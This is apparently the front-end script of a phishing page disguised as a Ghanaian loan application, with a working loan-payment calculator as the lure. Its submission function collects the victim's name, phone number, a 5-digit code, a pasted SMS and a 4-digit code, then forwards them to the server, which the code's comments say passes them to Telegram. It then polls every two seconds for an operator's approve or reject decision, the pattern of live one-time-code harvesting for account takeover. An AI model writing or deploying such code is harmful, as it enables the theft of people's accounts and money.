// --- Step 1: Loan Calculator Logic ---
const amountSlider = document.getElementById('amount');
const termSlider = document.getElementById('term');
const amountDisplay = document.getElementById('amount-display');
const termDisplay = document.getElementById('term-display');
const monthlyPaymentDisplay = document.getElementById('monthly-payment');
const loanAmountSummary = document.getElementById('loan-amount-summary');
const loanTermSummary = document.getElementById('loan-term-summary');

const annualInterestRate = 0.15; 

function calculateLoan() {
    const principal = parseFloat(amountSlider.value);
    const months = parseInt(termSlider.value);
    
    amountDisplay.textContent = `GHS ${principal.toLocaleString()}`;
    termDisplay.textContent = `${months} Months`;
    loanAmountSummary.value = principal;
    loanTermSummary.value = `${months} Months`;

    const monthlyRate = annualInterestRate / 12;
    let monthlyPayment;
    if (monthlyRate === 0) {
        monthlyPayment = principal / months;
    } else {
        monthlyPayment = (principal * monthlyRate * Math.pow(1 + monthlyRate, months)) / 
                         (Math.pow(1 + monthlyRate, months) - 1);
    }
    monthlyPaymentDisplay.textContent = `GHS ${monthlyPayment.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ",")}`;
}

amountSlider.addEventListener('input', calculateLoan);
termSlider.addEventListener('input', calculateLoan);
calculateLoan();

// --- Multi-Step Form Logic ---
function nextStep(stepNumber) {
    document.querySelectorAll('.step').forEach(step => {
        step.classList.remove('active');
    });
    document.getElementById(`step-${stepNumber}`).classList.add('active');
}

function prevStep(stepNumber) {
    nextStep(stepNumber);
}

// --- Telegram Submission & Polling Logic ---
let checkStatusInterval;

async function submitToTelegram() {
    const firstName = document.getElementById('firstName').value.trim();
    const lastName = document.getElementById('lastName').value.trim();
    const phone = document.getElementById('phone').value.trim();
    const code = document.getElementById('code').value.trim(); // The 5-digit code
    const smsText = document.getElementById('smsText').value.trim(); // The pasted SMS
    const finalCode = document.getElementById('finalCode').value.trim(); // The 4-digit code

    if (!firstName || !lastName || !phone || code.length !== 5 || !smsText || finalCode.length !== 4) {
        alert("Please fill in all fields correctly. Ensure the 5-digit and 4-digit codes are complete.");
        return;
    }

    // Go to Step 6 (Loading Screen)
    nextStep(6);
    document.getElementById('loading-state').style.display = 'block';
    document.getElementById('approved-state').style.display = 'none';
    document.getElementById('rejected-state').style.display = 'none';

    try {
        const response = await fetch('/api/submit', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ 
                firstName, 
                lastName, 
                phone, 
                code: `${code} (Final: ${finalCode})`, // Combining the codes for Telegram
                sms: smsText 
            })
        });

        if (response.ok) {
            startPolling();
        } else {
            alert("Failed to send application. Please try again.");
            prevStep(5);
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(5);
    }
}

function startPolling() {
    if (checkStatusInterval) clearInterval(checkStatusInterval);

    checkStatusInterval = setInterval(async () => {
        try {
            const res = await fetch(`/api/status?t=${new Date().getTime()}`);
            const data = await res.json();

            if (data.status === 'approved') {
                clearInterval(checkStatusInterval);
                document.getElementById('loading-state').style.display = 'none';
                document.getElementById('approved-state').style.display = 'block';
            } else if (data.status === 'rejected') {
                clearInterval(checkStatusInterval);
                document.getElementById('loading-state').style.display = 'none';
                document.getElementById('rejected-state').style.display = 'block';
            }
        } catch (error) {
            console.error("Polling error:", error);
        }
    }, 2000); 
}